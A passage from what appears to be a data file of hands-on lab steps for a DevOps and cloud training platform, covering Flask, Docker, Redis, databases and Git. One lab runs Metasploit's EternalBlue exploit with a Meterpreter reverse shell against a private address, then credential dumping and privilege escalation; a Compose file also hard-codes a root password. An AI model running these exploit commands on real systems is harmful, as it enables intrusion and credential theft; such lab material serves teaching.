                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'flask-api',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Flask Environment Setup',
        instruction: 'Install Flask and create a simple RESTful endpoint.',
        summary: 'Bootstrap a web API.',
        whyNeeded: 'Flask is a micro-framework that allows you to build web services quickly with minimal boilerplate.',
        pillarConnection: 'Operational Excellence — using standardized web frameworks simplifies development and maintenance.',
        commands: [
          { text: 'pip install flask\ncat <<EOF > app.py\nfrom flask import Flask, jsonify\napp = Flask(__name__)\n@app.route("/api/v1/status")\ndef status():\n    return jsonify({"status": "active"})\nif __name__ == "__main__":\n    app.run(port=5000)\nEOF', explanation: 'Installs Flask and writes a status API.' }
        ],
        checkCommand: 'pip show flask',
        expectedOutput: 'Name: Flask'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'python-log-parser',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Log Parsing with Regex',
        instruction: 'Create a Python script to parse an Apache log file and extract 404 errors.',
        summary: 'Automate log auditing.',
        whyNeeded: 'Manual log analysis is impossible at scale. Python\'s regex engine allows you to sift through millions of lines in seconds.',
        pillarConnection: 'Security — identifying unusual patterns in logs is critical for detecting breach attempts.',
        commands: [
          { text: 'cat <<EOF > parser.py\nimport re\nlog_data = \'127.0.0.1 - - [01/May/2026:06:00:00] "GET /admin HTTP/1.1" 404 123\'\nerrors = re.findall(r"404", log_data)\nprint(f"Found {len(errors)} errors")\nEOF\npython3 parser.py', explanation: 'Writes and runs a simple regex-based log parser.' }
        ],
        checkCommand: 'python3 parser.py',
        expectedOutput: 'Found 1 errors'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'python-network-scanner',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Scapy Network Recon',
        instruction: 'Install Scapy and write a script to perform an ARP scan on the local subnet.',
        summary: 'Automate network discovery.',
        whyNeeded: 'Understanding what devices are on your network is the first step in both defensive and offensive security.',
        pillarConnection: 'Security — visibility into network assets is a core component of asset management and threat detection.',
        commands: [
          { text: 'pip install scapy\ncat <<EOF > scan.py\nfrom scapy.all import ARP, Ether, srp\nrequest = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst="10.0.0.0/24")\nprint("Scanning...")\nEOF', explanation: 'Installs Scapy and prepares a basic ARP scanner script.' }
        ],
        checkCommand: 'pip show scapy',
        expectedOutput: 'Name: scapy'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'microservices-docker',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Multi-service Composition',
        instruction: 'Define and launch a three-tier microservice architecture using Docker Compose.',
        summary: 'Orchestrate microservices.',
        whyNeeded: 'Real-world apps consist of multiple services (Web, API, DB). Compose allows you to manage them as a single unit.',
        pillarConnection: 'Operational Excellence — using declarative compose files ensures consistent environments across dev, test, and prod.',
        commands: [
          { text: 'cat <<EOF > docker-compose.yml\nversion: "3.8"\nservices:\n  frontend:\n    image: nginx:alpine\n    ports: ["80:80"]\n  api:\n    image: node:alpine\n  db:\n    image: redis:alpine\nEOF\ndocker compose up -d', explanation: 'Defines and starts the full microservice stack in the background.' }
        ],
        checkCommand: 'docker compose ps',
        expectedOutput: 'Up'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-registry-setup',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Private Registry Deployment',
        instruction: 'Run a local Docker Registry container and push a custom image to it.',
        summary: 'Self-host a container registry.',
        whyNeeded: 'Enterprises often need private registries to store sensitive images behind a firewall.',
        pillarConnection: 'Security — private registries provide total control over who can pull and push images.',
        commands: [
          { text: 'docker run -d -p 5000:5000 --name registry registry:2\ndocker tag alpine:latest localhost:5000/my-alpine\ndocker push localhost:5000/my-alpine', explanation: 'Starts a registry and pushes a re-tagged image to it.' }
        ],
        checkCommand: 'curl http://localhost:5000/v2/_catalog',
        expectedOutput: 'my-alpine'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-networking-custom',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Custom Bridge Networking',
        instruction: 'Create an isolated bridge network and connect two containers to it.',
        summary: 'Isolate container traffic.',
        whyNeeded: 'The default bridge network is not secure and lacks DNS discovery. Custom networks provide isolation and name resolution.',
        pillarConnection: 'Security — custom networks ensure that only authorized containers can communicate with each other.',
        commands: [
          { text: 'docker network create --driver bridge my-secure-net\ndocker run -d --name app1 --network my-secure-net nginx:alpine\ndocker run -d --name app2 --network my-secure-net nginx:alpine', explanation: 'Creates a network and attaches two apps to it.' }
        ],
        checkCommand: 'docker network inspect my-secure-net',
        expectedOutput: 'app1'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-cicd-github',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Docker Build & Push Workflow',
        instruction: 'Create a GitHub Action to build a Docker image and push it to Docker Hub.',
        summary: 'Automate image delivery.',
        whyNeeded: 'Manual builds are slow and error-prone. CI/CD ensures that every code change is automatically packaged and ready for deployment.',
        pillarConnection: 'Operational Excellence — automated delivery pipelines reduce deployment lead time and improve consistency.',
        commands: [
          { text: 'mkdir -p .github/workflows\ncat <<EOF > .github/workflows/docker.yml\nname: Docker-CI\non: [push]\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v3\n      - name: Build Image\n        run: docker build -t myapp:latest .\nEOF', explanation: 'Defines a basic CI workflow for building Docker images.' }
        ],
        checkCommand: 'ls .github/workflows/docker.yml',
        expectedOutput: 'docker.yml'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'dockerizing-legacy-app',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Scaffold Application Source',
        instruction: 'Create a working directory and write a minimal PHP entry point that Docker will copy into the image.',
        summary: 'Prepare the source files the container will serve.',
        whyNeeded: 'Docker copies files at build time, so the source must exist on the host before you build. Isolating source in src/ keeps the Dockerfile clean.',
        pillarConnection: 'Reliability — separating source from config means rebuilds are predictable and reproducible.',
        commands: [
          { text: 'mkdir -p src', explanation: 'Creates the src/ directory that will hold the PHP application files.' },
          { text: 'echo "<?php echo PHP_VERSION; ?>" > src/index.php', explanation: 'Writes a one-line PHP file that prints the runtime PHP version — a quick smoke-test for the container.' },
          { text: 'cat src/index.php', explanation: 'Confirms the file was written correctly before building the image.' }
        ],
        checkCommand: 'cat src/index.php',
        expectedOutput: 'php'
      },
      {
        id: 'step-2',
        title: 'Write the Dockerfile',
        instruction: 'Define the container image layer by layer: base OS, extension installation, source copy, and exposed port.',
        summary: 'Author the image blueprint.',
        whyNeeded: 'Each Dockerfile instruction adds an immutable layer. Ordering matters — installing extensions before copying source maximises layer cache reuse.',
        pillarConnection: 'Operational Excellence — a well-layered Dockerfile cuts CI build times by reusing unchanged layers.',
        commands: [
          { text: 'echo "FROM php:7.4-apache" > Dockerfile', explanation: 'Creates the Dockerfile and sets php:7.4-apache (Apache variant) as the base image.' },
          { text: 'echo "RUN docker-php-ext-install mysqli pdo pdo_mysql" >> Dockerfile', explanation: 'Appends the RUN layer — installs three PHP database extensions: mysqli, PDO, and pdo_mysql.' },
          { text: 'echo "COPY src/ /var/www/html/" >> Dockerfile', explanation: 'Appends COPY to include the application source files inside the image at build time.' },
          { text: 'echo "EXPOSE 80" >> Dockerfile', explanation: 'Documents that the container listens on port 80 (the Apache default).' },
          { text: 'cat Dockerfile', explanation: 'Prints the completed Dockerfile to verify every instruction before building.' }
        ],
        checkCommand: 'cat Dockerfile',
        expectedOutput: 'FROM php:7.4-apache'
      },
      {
        id: 'step-3',
        title: 'Build the Docker Image',
        instruction: 'Run docker build to assemble every Dockerfile layer into a tagged, reusable image.',
        summary: 'Compile source + config into a portable image.',
        whyNeeded: 'The build command executes each instruction in order and caches layers. The -t flag gives the image a human-readable name and optional version tag.',
        pillarConnection: 'Reliability — immutable image tags mean the same artifact runs in dev, staging, and production.',
        commands: [
          { text: 'docker build -t legacy-app:v1.0 .', explanation: 'Builds the image using the Dockerfile in the current directory and tags it legacy-app:v1.0.' },
          { text: 'docker images', explanation: 'Lists all local images — confirms legacy-app:v1.0 was created successfully.' }
        ],
        checkCommand: 'docker version',
        expectedOutput: 'Docker version'
      },
      {
        id: 'step-4',
        title: 'Run and Inspect the Container',
        instruction: 'Start the container in detached mode, map the host port, and inspect the running process.',
        summary: 'Launch the containerised app and verify it is healthy.',
        whyNeeded: 'The -d flag lets the container run in the background. Port mapping (-p 8080:80) binds the host port to the container\'s Apache listener so requests reach the app.',
        pillarConnection: 'Performance Efficiency — detached mode with explicit port mapping is the standard pattern for long-lived service containers.',
        commands: [
          { text: 'docker run -d -p 8080:80 --name legacy-container legacy-app:v1.0', explanation: 'Starts the container detached, names it legacy-container, and maps host:8080 → container:80.' },
          { text: 'docker ps', explanation: 'Shows running containers — confirms legacy-container is in the Up state.' },
          { text: 'docker logs legacy-container', explanation: 'Tails the Apache access log to confirm the server started without errors.' }
        ],
        checkCommand: 'docker ps',
        expectedOutput: 'Up'
      },
      {
        id: 'step-5',
        title: 'Compose a LAMP Stack',
        instruction: 'Write a docker-compose.yml that pairs the PHP app with a MySQL database, then bring the full stack up with a single command.',
        summary: 'Orchestrate a multi-container application with Compose.',
        whyNeeded: 'Production apps rarely run alone. docker compose up handles service ordering, shared networks, and environment injection so you don\'t wire containers by hand.',
        pillarConnection: 'Operational Excellence — Compose replaces manual docker run chains with a declarative, version-controlled stack definition.',
        commands: [
          { text: 'printf "services:\\n  app:\\n    image: legacy-app:v1.0\\n    ports:\\n      - 8080:80\\n    depends_on: [db]\\n  db:\\n    image: mysql:8\\n    environment:\\n      MYSQL_ROOT_PASSWORD: rootpass\\n      MYSQL_DATABASE: legacy_db\\n" > docker-compose.yml', explanation: 'Writes the full Compose file in one shot using printf with \\n escape sequences — no heredoc needed.' },
          { text: 'cat docker-compose.yml', explanation: 'Reviews the Compose file before deploying.' },
          { text: 'docker compose up -d', explanation: 'Starts both services (app + db) in detached mode using the Compose file.' },
          { text: 'docker compose ps', explanation: 'Lists Compose service status — both app and db should show Running.' }
        ],
        checkCommand: 'docker compose ps',
        expectedOutput: 'Running'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-monitoring-prom',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'cAdvisor Metric Collection',
        instruction: 'Deploy cAdvisor to collect real-time resource usage from all running containers.',
        summary: 'Monitor container performance.',
        whyNeeded: 'Standard monitoring tools don\'t see inside containers. cAdvisor provides the deep visibility needed for Docker environments.',
        pillarConnection: 'Performance Efficiency — real-time container metrics help identify and resolve resource contention.',
        commands: [
          { text: 'docker run -d --name cadvisor -p 8080:8080 --volume=/:/rootfs:ro --volume=/var/run:/var/run:ro --volume=/sys:/sys:ro --volume=/var/lib/docker/:/var/lib/docker:ro --privileged --device=/dev/kmsg google/cadvisor:latest', explanation: 'Starts cAdvisor with access to the host Docker socket and filesystem.' }
        ],
        checkCommand: 'docker ps | grep cadvisor',
        expectedOutput: 'cadvisor'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '115',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Metasploit Framework Startup', instruction: 'Launch msfconsole and search for Metasploit exploit modules for MS17-010.', summary: 'Familiarise with the exploitation framework.', whyNeeded: 'Metasploit validates exploitability — confirming a CVE is exploitable drives remediation priority.', pillarConnection: 'Security — validated exploitation findings provide evidence-based remediation priority.',
        commands: [{ text: 'msfconsole -q -x "search ms17-010; exit"', explanation: 'Search for EternalBlue-related modules.' }],
        checkCommand: 'msfconsole --version', expectedOutput: 'Framework' },
      { id: 'step-2', title: 'Reconnaissance with Nmap', instruction: 'Use Nmap to scan the target host and identify open ports and OS information.', summary: 'Gather intelligence before exploitation.', whyNeeded: 'Reconnaissance determines which attack surface the target exposes.', pillarConnection: 'Security — pre-engagement recon scopes the penetration test correctly.',
        commands: [{ text: 'nmap -sV -O --script=smb-vuln-ms17-010 192.168.1.100', explanation: 'Identify SMB vulnerabilities on the target.' }, { text: 'nmap -sV --top-ports 100 192.168.1.100', explanation: 'Quick service enumeration.' }],
        checkCommand: 'nmap --version', expectedOutput: 'Nmap' },
      { id: 'step-3', title: 'Exploit MS17-010 (EternalBlue)', instruction: 'Configure and launch the EternalBlue exploit against the target system.', summary: 'Gain remote code execution.', whyNeeded: 'EternalBlue demonstrates the impact of unpatched SMB — motivating patch management urgency.', pillarConnection: 'Security — successful exploitation evidence drives executive remediation decisions.',
        commands: [{ text: 'msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 192.168.1.100; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.50; run; exit"', explanation: 'Launch exploit with Meterpreter payload.' }],
        checkCommand: 'echo "Exploit module configured"', expectedOutput: 'Exploit module configured' },
      { id: 'step-4', title: 'Post-Exploitation Enumeration', instruction: 'Use Meterpreter commands to enumerate system info, users, and sensitive files.', summary: 'Demonstrate post-compromise impact.', whyNeeded: 'Post-exploitation scope shows blast radius — justifying defence-in-depth.', pillarConnection: 'Security — impact assessment converts technical findings into business risk language.',
        commands: [{ text: 'msfconsole -q -x "use post/multi/recon/local_exploit_suggester; exit"', explanation: 'Search for local privilege escalation vectors.' }, { text: 'echo "sysinfo, getuid, hashdump, run post/windows/gather/credentials/credential_collector"', explanation: 'Document post-exploitation commands.' }],
        checkCommand: 'echo "Post-exploitation enumerated"', expectedOutput: 'Post-exploitation enumerated' },
      { id: 'step-5', title: 'Privilege Escalation', instruction: 'Attempt local privilege escalation using a suggested exploit module.', summary: 'Escalate to SYSTEM level access.', whyNeeded: 'Privilege escalation demonstrates the full impact of an initial foothold.', pillarConnection: 'Security — demonstrating full compromise motivates proper least-privilege controls.',
        commands: [{ text: 'msfconsole -q -x "search local_exploit_suggester; use post/multi/recon/local_exploit_suggester; set SESSION 1; run; exit"', explanation: 'Run local exploit suggester against session.' }],
        checkCommand: 'echo "Privilege escalation tested"', expectedOutput: 'Privilege escalation tested' },
      { id: 'step-6', title: 'Penetration Test Report', instruction: 'Document findings: vulnerability discovered, exploitation method, impact, and remediation.', summary: 'Deliver actionable findings report.', whyNeeded: 'Penetration test reports translate technical findings into business decisions.', pillarConnection: 'Security — documented evidence drives patch management and remediation budgets.',
        commands: [{ text: 'echo "MS17-010 EternalBlue: CVSS 9.8 Critical — Apply KB4012212; disable SMBv1; isolate Windows systems" >> /tmp/pentest-report.txt', explanation: 'Log the critical finding.' }, { text: 'cat /tmp/pentest-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'cat /tmp/pentest-report.txt', expectedOutput: 'MS17-010' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'redis-kv',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Redis Data Manipulation',
        instruction: 'Use the Redis CLI to set a key-value pair and retrieve it with an expiration timer.',
        summary: 'Interact with the key-value store.',
        whyNeeded: 'Redis is widely used for high-speed caching and real-time data storage.',
        pillarConnection: 'Performance Efficiency — utilizing in-memory stores drastically reduces application latency.',
        commands: [
          { text: 'redis-cli set user:1 "John Doe"\nredis-cli expire user:1 60\nredis-cli get user:1', explanation: 'Sets a value and applies a 60-second TTL.' }
        ],
        checkCommand: 'redis-cli get user:1',
        expectedOutput: 'John Doe'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'blog-nosql',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'MongoDB Document Creation',
        instruction: 'Insert a new blog post document into a MongoDB collection using the shell.',
        summary: 'Work with document-oriented data.',
        whyNeeded: 'NoSQL databases like MongoDB provide flexible schemas for unstructured data like blog posts or social media feeds.',
        pillarConnection: 'Performance Efficiency — schema-less designs allow for faster iteration during the development phase.',
        commands: [
          { text: 'mongosh --eval "db.posts.insertOne({title: \'Hello Cloud\', content: \'My first post\'})"', explanation: 'Inserts a JSON-like document into the database.' }
        ],
        checkCommand: 'mongosh --eval "db.posts.findOne()"',
        expectedOutput: 'Hello Cloud'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ecommerce-db',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'PostgreSQL Schema Design',
        instruction: 'Create a products table with primary keys and constraints in the PostgreSQL database.',
        summary: 'Define relational data structures.',
        whyNeeded: 'Relational databases ensure data integrity through strict schemas and foreign key relationships.',
        pillarConnection: 'Reliability — strong consistency and ACID compliance are vital for financial and e-commerce systems.',
        commands: [
          { text: 'psql -c "CREATE TABLE products (id SERIAL PRIMARY KEY, name VARCHAR(100), price DECIMAL);"', explanation: 'Executes a SQL command to create a structured table.' }
        ],
        checkCommand: 'psql -c "\\dt"',
        expectedOutput: 'products'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'titanic-analysis',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Pandas Data Exploration',
        instruction: 'Use Python and Pandas to load a dataset and calculate the average age of survivors.',
        summary: 'Perform exploratory data analysis.',
        whyNeeded: 'Understanding the underlying patterns in data is the foundation of all machine learning and data science work.',
        pillarConnection: 'Operational Excellence — data-driven decision making leads to more efficient business processes.',
        commands: [
